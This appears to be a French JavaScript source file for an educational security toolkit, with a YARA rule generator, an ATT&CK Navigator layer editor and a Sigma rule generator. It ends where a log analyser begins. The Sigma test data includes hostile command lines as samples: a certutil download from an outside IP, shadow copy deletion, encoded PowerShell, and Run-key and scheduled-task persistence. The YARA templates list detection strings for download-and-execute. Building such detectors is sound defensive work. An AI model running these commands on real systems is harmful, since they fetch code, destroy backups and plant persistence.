// Cabinet pro (2/2) : générateur YARA, MITRE Navigator, générateur Sigma, analyseur de logs,
// laboratoire conformité, diagrammes réseau, coffre de mots de passe de démonstration, comparateur de configurations.
(() => {
  const P = H.pro, { lire, ecrire, tete, telecharger, md2html, gagner, log, earn, bulle, uid, auj, esc } = P;

  /* ======================= 39. GÉNÉRATEUR YARA ======================= */
  const KY = 'h51-yara';
  const YMOD = {
    ps: { nom: 'PowerShell_Charge_Encodee', desc: 'Script PowerShell qui décode du Base64 puis exécute le résultat', ch: [['a', 'texte', 'FromBase64String', 'nocase'], ['b', 'texte', 'Invoke-Expression', 'nocase'], ['c', 'texte', 'DownloadString', 'nocase']], cond: '2' },
    macro: { nom: 'Macro_Office_Auto', desc: 'Document Office avec macro à lancement automatique', ch: [['zip', 'hex', '50 4B 03 04', ''], ['vba', 'texte', 'vbaProject.bin', ''], ['auto', 'texte', 'AutoOpen', 'nocase']], cond: 'all' },
    upx: { nom: 'Executable_UPX', desc: 'Exécutable Windows compressé avec UPX', ch: [['mz', 'hex', '4D 5A', ''], ['u0', 'texte', 'UPX0', ''], ['u1', 'texte', 'UPX1', '']], cond: 'all' },
  };
  function yaraTexte(r) {
    const ids = r.ch.map(c => '$' + c[0]);
    const cond = r.cond === 'all' ? 'all of them' : r.cond === 'any' ? 'any of them' : r.cond === 'custom' ? (r.custom || 'any of them') : `${r.cond} of them`;
    return `rule ${r.nom.replace(/\W/g, '_') || 'Regle'} {\n  meta:\n    description = "${(r.desc || '').replace(/"/g, '\'')}"\n    author = "${(r.auteur || 'Hangar 51').replace(/"/g, '\'')}"\n    date = "${auj()}"\n  strings:\n${r.ch.map(([id, t, val, mod]) => t === 'hex' ? `    $${id} = { ${val.toUpperCase().replace(/[^0-9A-F?]/g, ' ').replace(/\s+/g, ' ').trim()} }` : `    $${id} = "${val.replace(/\\/g, '\\\\').replace(/"/g, '\\"')}"${mod ? ' ' + mod : ''}`).join('\n')}\n  condition:\n    ${cond}\n}`;
  }
  H.view('yara-gen', {
    title: 'Générateur de règles YARA', icon: 'yara-gen', sub: 'Créer et tester des règles sur des échantillons', zone: 'Cabinet pro',
    render(v) {
      const s = lire(KY, { r: structuredClone({ ...YMOD.ps, auteur: '' }), regles: [], main: '' }), save = () => ecrire(KY, s);
      let res = null, perso = null;
      const texte = () => s.main || yaraTexte(s.r);
      async function tester() {
        const E = H.malware?.ECH || [], T = [];
        for (const e of E) { const b = await e[3](); try { const r = H.malware.yara(texte(), b); T.push([e[1], e[4], r.ok, r.res]); } catch (er) { return { err: er.message }; } }
        if (perso) { try { const r = H.malware.yara(texte(), perso.b); T.push([perso.nom + ' (ton fichier)', null, r.ok, r.res]); } catch (er) { return { err: er.message }; } }
        return { T };
      }
      const draw = async msg => {
        const r = s.r;
        v.innerHTML = tete('Générateur de règles YARA', 'YARA décrit un fichier malveillant par des chaînes de texte ou d\'octets et une condition. Construis ta règle, puis teste-la sur les échantillons inertes du laboratoire malware : une bonne règle attrape les échantillons malveillants visés sans déclencher sur le fichier sain.', '#eb5757') + bulle(msg) +
          `<div class="grid2"><div class="card"><div class="row" style="gap:6px"><select id="ya-mod"><option value="">📄 Modèle…</option>${Object.entries(YMOD).map(([k, m]) => `<option value="${k}">${m.nom}</option>`).join('')}</select>${s.regles.length ? `<select id="ya-lib"><option value="">📚 Mes règles (${s.regles.length})…</option>${s.regles.map((x, i) => `<option value="${i}">${esc(x.nom)}</option>`).join('')}</select>` : ''}</div>
            <div class="pro-form"><label class="pro-f"><span>Nom de la règle</span><input data-y="nom" value="${esc(r.nom)}"></label><label class="pro-f"><span>Auteur</span><input data-y="auteur" value="${esc(r.auteur || '')}"></label><label class="pro-f large"><span>Description</span><input data-y="desc" value="${esc(r.desc)}"></label></div>
            <h4>Chaînes</h4>${r.ch.map(([id, t, val, mod], i) => `<div class="ya-ch"><input data-c="${i}:0" value="${esc(id)}" style="width:60px" title="identifiant"><select data-c="${i}:1"><option ${t === 'texte' ? 'selected' : ''}>texte</option><option ${t === 'hex' ? 'selected' : ''}>hex</option></select><input data-c="${i}:2" value="${esc(val)}" placeholder="${t === 'hex' ? '4D 5A ?? 00' : 'texte'}" style="flex:1">${t === 'texte' ? `<select data-c="${i}:3"><option value="">—</option>${['nocase', 'wide', 'ascii', 'nocase wide'].map(m => `<option ${mod === m ? 'selected' : ''}>${m}</option>`).join('')}</select>` : ''}<button class="icon-btn" data-cs="${i}">✕</button></div>`).join('')}
            <button class="btn" id="ya-addc">➕ Chaîne</button>
            <h4>Condition</h4><div class="row" style="gap:6px"><select data-y="cond"><option value="any" ${r.cond === 'any' ? 'selected' : ''}>au moins une (any of them)</option><option value="all" ${r.cond === 'all' ? 'selected' : ''}>toutes (all of them)</option>${r.ch.slice(1, -1).map((_, i) => `<option value="${i + 2}" ${r.cond == i + 2 ? 'selected' : ''}>au moins ${i + 2} (${i + 2} of them)</option>`).join('')}<option value="custom" ${r.cond === 'custom' ? 'selected' : ''}>personnalisée</option></select>${r.cond === 'custom' ? `<input data-y="custom" value="${esc(r.custom || '$a and not $b')}" style="flex:1">` : ''}</div></div>
          <div><div class="card"><h3>📜 Règle générée</h3><textarea id="ya-txt" rows="14" spellcheck="false">${esc(texte())}</textarea><p class="hint">${s.main ? '✏️ Modifiée à la main. <a href="#" id="ya-reset">Revenir au formulaire</a>' : 'Tu peux aussi l\'éditer directement.'}</p>
            <div class="row" style="gap:6px;flex-wrap:wrap"><button class="btn primary" id="ya-test">▶ Tester</button><label class="btn">📁 Tester sur un fichier à moi<input type="file" id="ya-f" hidden></label><button class="btn" id="ya-save">💾 Garder</button><button class="btn" id="ya-dl">⬇ .yar</button></div></div>
            <div class="card" id="ya-res"><p class="hint">Lance le test pour voir quels échantillons la règle détecte.</p></div></div></div>`;
        const re = () => { const t = H.$('#ya-txt', v); if (t && !s.main) t.value = yaraTexte(s.r); };
        H.$$('[data-y]', v).forEach(i => i[i.tagName === 'SELECT' ? 'onchange' : 'oninput'] = () => { r[i.dataset.y] = i.value; s.main = ''; save(); if (i.tagName === 'SELECT') draw(); else re(); });
        H.$$('[data-c]', v).forEach(i => i[i.tagName === 'SELECT' ? 'onchange' : 'oninput'] = () => { const [n, k] = i.dataset.c.split(':').map(Number); r.ch[n][k] = i.value; s.main = ''; save(); if (i.tagName === 'SELECT' && k === 1) draw(); else re(); });
        H.$$('[data-cs]', v).forEach(b => b.onclick = () => { r.ch.splice(+b.dataset.cs, 1); s.main = ''; save(); draw(); });
        H.$('#ya-addc', v).onclick = () => { r.ch.push([String.fromCharCode(97 + r.ch.length % 26) + (r.ch.length >= 26 ? r.ch.length : ''), 'texte', '', '']); save(); draw(); };
        H.$('#ya-mod', v).onchange = e => { const m = YMOD[e.target.value]; if (m) { s.r = structuredClone({ ...m, auteur: r.auteur }); s.main = ''; save(); draw(); } };
        const lib = H.$('#ya-lib', v); if (lib) lib.onchange = e => { const x = s.regles[+e.target.value]; if (x) { s.r = structuredClone(x.r); s.main = x.main || ''; save(); draw(); } };
        H.$('#ya-txt', v).oninput = e => { s.main = e.target.value; save(); };
        const rs = H.$('#ya-reset', v); if (rs) rs.onclick = e => { e.preventDefault(); s.main = ''; save(); draw(); };
        H.$('#ya-f', v).onchange = async e => { const f = e.target.files[0]; if (!f) return; perso = { nom: f.name, b: new Uint8Array(await f.arrayBuffer()) }; H.$('#ya-test', v).click(); };
        H.$('#ya-test', v).onclick = async () => {
          const o = await tester(), box = H.$('#ya-res', v);
          if (o.err) { box.innerHTML = `<div class="rp-bulle rpb-ko">Erreur dans la règle : ${esc(o.err)}</div>`; return; }
          const vp = o.T.filter(t => t[1] === true && t[2]).length, fp = o.T.filter(t => t[1] === false && t[2]).length, mal = o.T.filter(t => t[1] === true).length;
          box.innerHTML = `<h3>🧪 Résultats</h3><table class="pro-tab"><tr><th>Échantillon</th><th>Nature</th><th>Détecté</th><th>Chaînes trouvées</th></tr>${o.T.map(([n, mal2, ok, rr]) => `<tr class="${mal2 === false && ok ? 'fp' : ''}"><td>${esc(n)}</td><td>${mal2 === true ? '🦠 malveillant' : mal2 === false ? '✅ sain' : '❔'}</td><td>${ok ? '🎯 oui' : '—'}</td><td><code>${Object.entries(rr).filter(([, x]) => x).map(([k]) => '$' + k).join(' ') || '—'}</code></td></tr>`).join('')}</table>
            <div class="rp-bulle rpb-${fp ? 'ko' : 'ok'}">${vp}/${mal} échantillon(s) malveillant(s) détecté(s), ${fp} faux positif(s).${fp ? ' Ta règle est trop large : ajoute une chaîne plus spécifique ou durcis la condition.' : vp ? ' Pas de faux positif : bonne règle !' : ''}</div>`;
          log(`Règle YARA testée : ${vp} détection(s), ${fp} faux positif(s)`); if (vp && !fp) earn('chasseur-yara');
        };
        H.$('#ya-save', v).onclick = () => { const nom = (texte().match(/rule\s+(\w+)/) || [])[1] || r.nom; s.regles = s.regles.filter(x => x.nom !== nom); s.regles.unshift({ nom, r: structuredClone(r), main: s.main }); save(); draw(['ok', `✔ Règle « ${esc(nom)} » gardée.`]); };
        H.$('#ya-dl', v).onclick = () => telecharger(((texte().match(/rule\s+(\w+)/) || [])[1] || 'regle') + '.yar', texte(), 'text/plain');
      };
      draw();
    },
  });

  /* ======================= 40. MITRE ATT&CK NAVIGATOR ======================= */
  const TACT = [
    ['TA0043', 'Reconnaissance', [['T1595', 'Active Scanning'], ['T1592', 'Gather Victim Host Information'], ['T1589', 'Gather Victim Identity Information'], ['T1598', 'Phishing for Information']]],
    ['TA0042', 'Resource Development', [['T1583', 'Acquire Infrastructure'], ['T1587', 'Develop Capabilities'], ['T1585', 'Establish Accounts'], ['T1588', 'Obtain Capabilities']]],
    ['TA0001', 'Initial Access', [['T1566', 'Phishing'], ['T1190', 'Exploit Public-Facing Application'], ['T1133', 'External Remote Services'], ['T1078', 'Valid Accounts'], ['T1195', 'Supply Chain Compromise']]],
    ['TA0002', 'Execution', [['T1059', 'Command and Scripting Interpreter'], ['T1204', 'User Execution'], ['T1053', 'Scheduled Task/Job'], ['T1047', 'Windows Management Instrumentation']]],
    ['TA0003', 'Persistence', [['T1547', 'Boot or Logon Autostart Execution'], ['T1136', 'Create Account'], ['T1543', 'Create or Modify System Process'], ['T1505', 'Server Software Component']]],
    ['TA0004', 'Privilege Escalation', [['T1068', 'Exploitation for Privilege Escalation'], ['T1548', 'Abuse Elevation Control Mechanism'], ['T1055', 'Process Injection']]],
    ['TA0005', 'Defense Evasion', [['T1070', 'Indicator Removal'], ['T1027', 'Obfuscated Files or Information'], ['T1562', 'Impair Defenses'], ['T1036', 'Masquerading']]],
    ['TA0006', 'Credential Access', [['T1110', 'Brute Force'], ['T1003', 'OS Credential Dumping'], ['T1558', 'Steal or Forge Kerberos Tickets'], ['T1555', 'Credentials from Password Stores']]],
    ['TA0007', 'Discovery', [['T1087', 'Account Discovery'], ['T1046', 'Network Service Discovery'], ['T1082', 'System Information Discovery'], ['T1018', 'Remote System Discovery']]],
    ['TA0008', 'Lateral Movement', [['T1021', 'Remote Services'], ['T1570', 'Lateral Tool Transfer'], ['T1550', 'Use Alternate Authentication Material']]],
    ['TA0009', 'Collection', [['T1005', 'Data from Local System'], ['T1114', 'Email Collection'], ['T1560', 'Archive Collected Data']]],
    ['TA0011', 'Command and Control', [['T1071', 'Application Layer Protocol'], ['T1105', 'Ingress Tool Transfer'], ['T1572', 'Protocol Tunneling'], ['T1090', 'Proxy']]],
    ['TA0010', 'Exfiltration', [['T1041', 'Exfiltration Over C2 Channel'], ['T1567', 'Exfiltration Over Web Service'], ['T1048', 'Exfiltration Over Alternative Protocol']]],
    ['TA0040', 'Impact', [['T1486', 'Data Encrypted for Impact'], ['T1490', 'Inhibit System Recovery'], ['T1489', 'Service Stop'], ['T1485', 'Data Destruction']]],
  ];
  const COUL = { menace: ['transparent', '#f2c94c55', '#f2994a99', '#eb5757'], couverture: ['transparent', '#56ccf255', '#2f80ed99', '#2bb3a3'] };
  H.view('mitre-navigator', {
    title: 'MITRE Navigator', icon: 'mitre-navigator', sub: 'Cartographier les techniques ATT&CK', zone: 'Cabinet pro',
    render(v) {
      const K = 'h51-navigator', s = lire(K, { calque: 'menace', menace: {}, couverture: {}, notes: {}, q: '' }), save = () => ecrire(K, s);
      const draw = msg => {
        const mode = s.calque, ecart = mode === 'ecarts';
        const cell = id => { if (ecart) { const m = s.menace[id] || 0, c = s.couverture[id] || 0; return m && !c ? ['#eb5757', 'non couverte'] : m && c < m ? ['#f2994a99', 'couverture partielle'] : m ? ['#6fcf7f99', 'couverte'] : ['transparent', '']; } const n = s[mode][id] || 0; return [COUL[mode][n], n ? 'niveau ' + n : '']; };
        const ids = TACT.flatMap(t => t[2].map(x => x[0])), nm = ids.filter(i => s.menace[i]).length, nc = ids.filter(i => s.menace[i] && !s.couverture[i]).length;
        v.innerHTML = tete('MITRE ATT&CK Navigator', 'La matrice ATT&CK (Enterprise) classe les techniques des attaquants par tactique. Colore le calque « Menace » avec les techniques d\'un groupe, le calque « Couverture » avec ce que tu sais détecter : la vue « Écarts » montre en rouge ce qui n\'est pas couvert. Sélection des techniques principales, identifiants réels.', '#eb5757') + bulle(msg) +
          `<div class="card row" style="gap:6px;flex-wrap:wrap"><div class="tabs" style="margin:0;border:0">${[['menace', '🔴 Menace'], ['couverture', '🔵 Couverture'], ['ecarts', '⚖️ Écarts']].map(([k, n]) => `<button class="tab ${mode === k ? 'active' : ''}" data-cal="${k}">${n}</button>`).join('')}</div>
            <input id="nv-q" placeholder="🔎 T1059, phishing…" value="${esc(s.q)}" style="width:170px"><select id="nv-grp"><option value="">🎯 Charger un groupe (Threat Intel)…</option>${Object.entries(H.threatintel?.GROUPES || {}).map(([k, g]) => `<option value="${k}">${esc(g.nom)}</option>`).join('')}</select>
            <button class="btn" id="nv-vider">🧹 Vider le calque</button><button class="btn" id="nv-json">⬇ Calque JSON</button><label class="btn">⬆ Importer<input type="file" id="nv-imp" accept=".json" hidden></label></div>
          <div class="stats"><div class="stat"><b>${nm}</b><span>techniques de la menace</span></div><div class="stat"><b>${ids.filter(i => s.couverture[i]).length}</b><span>techniques couvertes</span></div><div class="stat"><b style="color:${nc ? '#eb5757' : '#6fcf7f'}">${nc}</b><span>écarts</span></div></div>
          <p class="hint">${ecart ? 'Vue en lecture seule : rouge = menace non détectée, orange = détection plus faible que la menace, vert = couvert.' : 'Clique sur une technique pour augmenter son niveau (0 → 3) ; clic droit ou appui long pour la remettre à 0.'}</p>
          <div class="nv-mat">${TACT.map(([tid, tn, T]) => `<div class="nv-col"><div class="nv-tac"><b>${tn}</b><small>${tid}</small></div>${T.map(([id, n]) => { const [bg, t] = cell(id), q = s.q.toLowerCase(), cache = q && !(id + n).toLowerCase().includes(q); return `<button class="nv-t ${cache ? 'cache' : ''}" data-t="${id}" style="background:${bg}" title="${id} ${n}${t ? ' · ' + t : ''}"><code>${id}</code>${n}</button>`; }).join('')}</div>`).join('')}</div>`;
        H.$$('[data-cal]', v).forEach(b => b.onclick = () => { s.calque = b.dataset.cal; save(); draw(); });
        const q = H.$('#nv-q', v); q.oninput = () => { s.q = q.value; save(); H.$$('.nv-t', v).forEach(b => b.classList.toggle('cache', !!s.q && !(b.dataset.t + b.textContent).toLowerCase().includes(s.q.toLowerCase()))); };
        H.$$('[data-t]', v).forEach(b => { if (ecart) return; b.onclick = () => { const L = s[mode]; L[b.dataset.t] = ((L[b.dataset.t] || 0) + 1) % 4; save(); draw(); }; b.oncontextmenu = e => { e.preventDefault(); delete s[mode][b.dataset.t]; save(); draw(); }; });
        H.$('#nv-grp', v).onchange = e => { const g = H.threatintel.GROUPES[e.target.value]; if (!g) return; g.ttp.forEach(([id]) => { const p = id.split('.')[0]; if (ids.includes(p)) s.menace[p] = 3; }); s.calque = 'menace'; save(); log(`MITRE Navigator : techniques de ${g.nom} chargées`); earn('cartographe-attack'); draw(['ok', `✔ ${g.ttp.length} techniques de ${esc(g.nom)} ajoutées au calque Menace. Passe sur « Couverture » pour indiquer ce que tu détectes.`]); };
        H.$('#nv-vider', v).onclick = () => { if (ecart) return; s[mode] = {}; save(); draw(); };
        H.$('#nv-json', v).onclick = () => { const L = ecart ? 'menace' : mode; telecharger(`calque-${L}.json`, JSON.stringify({ name: `Hangar 51 · ${L}`, versions: { attack: '15', navigator: '5.0', layer: '4.5' }, domain: 'enterprise-attack', description: 'Calque exporté depuis le Hangar 51', techniques: Object.entries(s[L]).filter(([, n]) => n).map(([id, n]) => ({ techniqueID: id, score: n, color: COUL[L][n].slice(0, 7), comment: '' })), gradient: { colors: ['#ffffff', COUL[L][3]], minValue: 0, maxValue: 3 } }, null, 2), 'application/json'); };
        H.$('#nv-imp', v).onchange = async e => { try { const d = JSON.parse(await e.target.files[0].text()), L = ecart ? 'menace' : mode; (d.techniques || []).forEach(t => { const p = String(t.techniqueID || '').split('.')[0]; if (ids.includes(p)) s[L][p] = Math.max(1, Math.min(3, Math.round(+t.score || 3))); }); save(); draw(['ok', '✔ Calque importé (techniques de la sélection uniquement).']); } catch { draw(['ko', 'Fichier de calque non reconnu.']); } };
        if (nm >= 4 && !nc) earn('couverture-totale');
      };
      draw();
    },
  });

  /* ======================= 41. GÉNÉRATEUR SIGMA ======================= */
  const EVTS = [
    { Image: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', CommandLine: '"chrome.exe" --profile-directory=Default', ParentImage: 'C:\\Windows\\explorer.exe', User: 'VALDORNE\\lea', mal: 0 },
    { Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: 'powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA', ParentImage: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', User: 'VALDORNE\\compta', mal: 1 },
    { Image: 'C:\\Windows\\System32\\certutil.exe', CommandLine: 'certutil.exe -urlcache -split -f http://203.0.113.7/a.txt C:\\Users\\Public\\a.exe', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'VALDORNE\\compta', mal: 1 },
    { Image: 'C:\\Windows\\System32\\vssadmin.exe', CommandLine: 'vssadmin.exe delete shadows /all /quiet', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'VALDORNE\\svc_backup', mal: 1 },
    { Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: 'powershell.exe Get-Service | Where-Object Status -eq Running', ParentImage: 'C:\\Windows\\explorer.exe', User: 'VALDORNE\\admin.it', mal: 0 },
    { Image: 'C:\\Windows\\System32\\reg.exe', CommandLine: 'reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MiseAJour /d C:\\Users\\Public\\maj.exe /f', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'VALDORNE\\compta', mal: 1 },
    { Image: 'C:\\Windows\\System32\\svchost.exe', CommandLine: 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p', ParentImage: 'C:\\Windows\\System32\\services.exe', User: 'NT AUTHORITY\\SYSTEM', mal: 0 },
    { Image: 'C:\\Windows\\System32\\wbem\\WMIC.exe', CommandLine: 'wmic.exe shadowcopy delete /nointeractive', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'VALDORNE\\svc_backup', mal: 1 },
    { Image: 'C:\\Windows\\System32\\notepad.exe', CommandLine: 'notepad.exe C:\\Users\\lea\\Documents\\notes.txt', ParentImage: 'C:\\Windows\\explorer.exe', User: 'VALDORNE\\lea', mal: 0 },
    { Image: 'C:\\Windows\\System32\\schtasks.exe', CommandLine: 'schtasks.exe /create /tn MiseAJour /tr C:\\Users\\Public\\maj.exe /sc onlogon /ru SYSTEM', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'VALDORNE\\compta', mal: 1 },
    { Image: 'C:\\Windows\\System32\\certutil.exe', CommandLine: 'certutil.exe -hashfile C:\\Install\\setup.msi SHA256', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'VALDORNE\\admin.it', mal: 0 },
    { Image: 'C:\\Windows\\System32\\cmd.exe', CommandLine: 'cmd.exe /c ipconfig /all', ParentImage: 'C:\\Windows\\explorer.exe', User: 'VALDORNE\\admin.it', mal: 0 },
  ];
  const SMOD = {
    certutil: { titre: 'Téléchargement de fichier avec certutil', desc: 'Détecte certutil utilisé pour télécharger un fichier.', niveau: 'high', tags: 'attack.command_and_control, attack.t1105', sel: [['selection', 'Image', 'endswith', '\\certutil.exe'], ['selection_dl', 'CommandLine', 'contains', '-urlcache\n/urlcache']], cond: 'selection and selection_dl', fp: 'Rares scripts d\'administration' },
    shadow: { titre: 'Suppression des clichés instantanés', desc: 'Suppression des sauvegardes Windows, typique d\'un rançongiciel.', niveau: 'critical', tags: 'attack.impact, attack.t1490', sel: [['sel_vss', 'CommandLine', 'contains', 'delete shadows'], ['sel_wmic', 'CommandLine', 'contains', 'shadowcopy delete']], cond: '1 of sel_*', fp: 'Très rares' },
    ps: { titre: 'PowerShell encodé lancé par Office', desc: 'Un document Office lance PowerShell avec une commande encodée.', niveau: 'high', tags: 'attack.execution, attack.t1059.001', sel: [['selection_parent', 'ParentImage', 'endswith', '\\WINWORD.EXE\n\\EXCEL.EXE\n\\POWERPNT.EXE'], ['selection_ps', 'CommandLine', 'contains', '-EncodedCommand\n-enc ']], cond: 'all of selection_*', fp: 'Aucun connu' },
  };
  const champ = (e, k) => String(e[k] ?? '');
  function sigmaMatch(r, e) {
    const res = {};
    r.sel.forEach(([nom, ch, mod, vals]) => {
      const V = String(vals).split('\n').filter(Boolean).map(x => x.toLowerCase()), x = champ(e, ch).toLowerCase();
      const t = val => mod === 'contains' ? x.includes(val) : mod === 'startswith' ? x.startsWith(val) : mod === 'endswith' ? x.endsWith(val) : mod === 're' ? (() => { try { return new RegExp(val, 'i').test(champ(e, ch)); } catch { return false; } })() : x === val;
      const ok = V.length ? V.some(t) : false;
      res[nom] = res[nom] === undefined ? ok : res[nom] && ok;
    });
    const noms = Object.keys(res);
    const grp = (q, motif) => { const re = new RegExp('^' + motif.replace(/\*/g, '.*') + '$'), L = motif === 'them' ? noms : noms.filter(n => re.test(n)); return q === 'all' ? L.length > 0 && L.every(n => res[n]) : L.some(n => res[n]); };
    let c = r.cond.replace(/\b(1|all) of ([\w*]+)/g, (_, q, m) => grp(q, m)).replace(/\b[a-z_][\w]*\b/gi, w => ['and', 'or', 'not', 'true', 'false'].includes(w) ? w : w in res ? res[w] : (() => { throw new Error('Sélection inconnue dans la condition : ' + w); })()).replace(/\band\b/g, '&&').replace(/\bor\b/g, '||').replace(/\bnot\b/g, '!');
    if (!/^[truefals&|!()\s]*$/.test(c)) throw new Error('Condition non comprise.');
    return !!Function('return (' + c + ')')();
  }
  function sigmaYAML(r) {
    const grp = {}; r.sel.forEach(([nom, ch, mod, vals]) => { (grp[nom] ||= []).push([ch + (mod && mod !== 'egal' ? '|' + mod : ''), String(vals).split('\n').filter(Boolean)]); });
    const q = x => /[:#'"{}\[\],&*?|<>=!%@`\\]|^\s|\s$/.test(x) ? `'${x.replace(/'/g, "''")}'` : x;
    return `title: ${r.titre}\nid: ${r.id}\nstatus: experimental\ndescription: ${r.desc}\nauthor: ${r.auteur || 'Hangar 51'}\ndate: ${auj().replace(/-/g, '/')}\ntags:\n${r.tags.split(',').map(t => t.trim()).filter(Boolean).map(t => `    - ${t}`).join('\n')}\nlogsource:\n    category: process_creation\n    product: windows\ndetection:\n${Object.entries(grp).map(([n, L]) => `    ${n}:\n${L.map(([k, V]) => V.length > 1 ? `        ${k}:\n${V.map(x => `            - ${q(x)}`).join('\n')}` : `        ${k}: ${q(V[0] || '')}`).join('\n')}`).join('\n')}\n    condition: ${r.cond}\nfalsepositives:\n    - ${r.fp || 'Inconnus'}\nlevel: ${r.niveau}\n`;
  }
  const nouvId = () => crypto.randomUUID ? crypto.randomUUID() : uid() + '-' + uid();
  H.view('sigma-gen', {
    title: 'Générateur Sigma', icon: 'sigma-gen', sub: 'Créer des règles de détection', zone: 'Cabinet pro',
    render(v) {
      const K = 'h51-sigma', s = lire(K, { r: { ...structuredClone(SMOD.certutil), id: nouvId(), auteur: '' }, regles: [] }), save = () => ecrire(K, s);
      const draw = msg => {
        const r = s.r;
        v.innerHTML = tete('Générateur Sigma', 'Sigma est un format ouvert pour écrire une règle de détection une seule fois et la convertir ensuite pour n\'importe quel SIEM. Construis la règle et teste-la sur 12 événements de création de processus Windows (fictifs) : vise toutes les lignes malveillantes concernées, sans faux positif.', '#56ccf2') + bulle(msg) +
          `<div class="grid2"><div class="card"><div class="row" style="gap:6px"><select id="sg-mod"><option value="">📄 Modèle…</option>${Object.entries(SMOD).map(([k, m]) => `<option value="${k}">${m.titre}</option>`).join('')}</select>${s.regles.length ? `<select id="sg-lib"><option value="">📚 Mes règles (${s.regles.length})…</option>${s.regles.map((x, i) => `<option value="${i}">${esc(x.titre)}</option>`).join('')}</select>` : ''}</div>
            <div class="pro-form"><label class="pro-f large"><span>Titre</span><input data-s="titre" value="${esc(r.titre)}"></label><label class="pro-f large"><span>Description</span><input data-s="desc" value="${esc(r.desc)}"></label><label class="pro-f"><span>Niveau</span><select data-s="niveau">${['informational', 'low', 'medium', 'high', 'critical'].map(n => `<option ${r.niveau === n ? 'selected' : ''}>${n}</option>`).join('')}</select></label><label class="pro-f"><span>Tags ATT&CK</span><input data-s="tags" value="${esc(r.tags)}"></label></div>
            <h4>Sélections <small class="hint">(plusieurs valeurs = OU, plusieurs champs sous le même nom = ET)</small></h4>${r.sel.map(([n, ch, mod, val], i) => `<div class="sg-sel"><input data-x="${i}:0" value="${esc(n)}" title="nom"><select data-x="${i}:1">${['Image', 'CommandLine', 'ParentImage', 'User'].map(c => `<option ${ch === c ? 'selected' : ''}>${c}</option>`).join('')}</select><select data-x="${i}:2">${[['egal', 'égal'], ['contains', 'contains'], ['startswith', 'startswith'], ['endswith', 'endswith'], ['re', 're']].map(([a, b]) => `<option value="${a}" ${mod === a ? 'selected' : ''}>${b}</option>`).join('')}</select><textarea data-x="${i}:3" rows="2" placeholder="une valeur par ligne">${esc(val)}</textarea><button class="icon-btn" data-xs="${i}">✕</button></div>`).join('')}<button class="btn" id="sg-add">➕ Sélection</button>
            <div class="pro-form"><label class="pro-f large"><span>Condition</span><input data-s="cond" value="${esc(r.cond)}" placeholder="selection and not filter · 1 of sel_* · all of them"></label><label class="pro-f large"><span>Faux positifs connus</span><input data-s="fp" value="${esc(r.fp)}"></label></div></div>
          <div><div class="card"><h3>📜 YAML</h3><pre class="out" id="sg-yaml"></pre><div class="row" style="gap:6px;flex-wrap:wrap"><button class="btn" id="sg-save">💾 Garder</button><button class="btn" id="sg-dl">⬇ .yml</button><button class="btn" id="sg-copy">📋 Copier</button></div></div>
          <div class="card"><h3>🧪 Test sur les événements</h3><div id="sg-res"></div></div></div></div>`;
        const maj = () => {
          H.$('#sg-yaml', v).textContent = sigmaYAML(r);
          const box = H.$('#sg-res', v);
          try {
            const R = EVTS.map(e => [e, sigmaMatch(r, e)]), vp = R.filter(([e, m]) => m && e.mal).length, fp = R.filter(([e, m]) => m && !e.mal).length;
            box.innerHTML = `<div class="rp-bulle rpb-${fp ? 'ko' : vp ? 'ok' : 'info'}">${vp} détection(s) malveillante(s), ${fp} faux positif(s).</div><div class="sg-evts">${R.map(([e, m]) => `<div class="sg-ev ${m ? (e.mal ? 'vp' : 'fp') : ''}"><span>${m ? (e.mal ? '🎯' : '⚠️') : e.mal ? '🦠' : '·'}</span><code>${esc(e.Image.split('\\').pop())}</code> <small>${esc(e.CommandLine)}</small><small class="hint" style="margin:0">parent : ${esc(e.ParentImage.split('\\').pop())} · ${esc(e.User)}</small></div>`).join('')}</div><p class="hint">🎯 vrai positif · ⚠️ faux positif · 🦠 malveillant non détecté (normal s'il ne relève pas de ta règle).</p>`;
            return { vp, fp };
          } catch (er) { box.innerHTML = `<div class="rp-bulle rpb-ko">${esc(er.message)}</div>`; return { vp: 0, fp: 0 }; }
        };
        maj();
        H.$$('[data-s]', v).forEach(i => i[i.tagName === 'SELECT' ? 'onchange' : 'oninput'] = () => { r[i.dataset.s] = i.value; save(); maj(); });
        H.$$('[data-x]', v).forEach(i => i[i.tagName === 'SELECT' ? 'onchange' : 'oninput'] = () => { const [n, k] = i.dataset.x.split(':').map(Number); r.sel[n][k] = i.value; save(); maj(); });
        H.$$('[data-xs]', v).forEach(b => b.onclick = () => { r.sel.splice(+b.dataset.xs, 1); save(); draw(); });
        H.$('#sg-add', v).onclick = () => { r.sel.push(['filter', 'User', 'contains', 'admin.it']); save(); draw(); };
        H.$('#sg-mod', v).onchange = e => { const m = SMOD[e.target.value]; if (m) { s.r = { ...structuredClone(m), id: nouvId(), auteur: r.auteur }; save(); draw(); } };
        const lib = H.$('#sg-lib', v); if (lib) lib.onchange = e => { const x = s.regles[+e.target.value]; if (x) { s.r = structuredClone(x); save(); draw(); } };
        H.$('#sg-save', v).onclick = () => { const { vp, fp } = maj(); s.regles = s.regles.filter(x => x.id !== r.id); s.regles.unshift(structuredClone(r)); save(); log(`Règle Sigma gardée : ${r.titre} (${vp} détections, ${fp} faux positifs)`); if (vp && !fp) earn('ingenieur-detection'); draw(['ok', '✔ Règle gardée.']); };
        H.$('#sg-dl', v).onclick = () => telecharger(r.titre.toLowerCase().normalize('NFD').replace(/[^a-z0-9]+/g, '_') + '.yml', sigmaYAML(r), 'text/yaml');
        H.$('#sg-copy', v).onclick = () => { navigator.clipboard?.writeText(sigmaYAML(r)); H.toast?.('📋 YAML copié'); };
      };
      draw();
    },
  });

  /* ======================= 42. ANALYSEUR DE LOGS ======================= */
  const ECH_LOGS = {
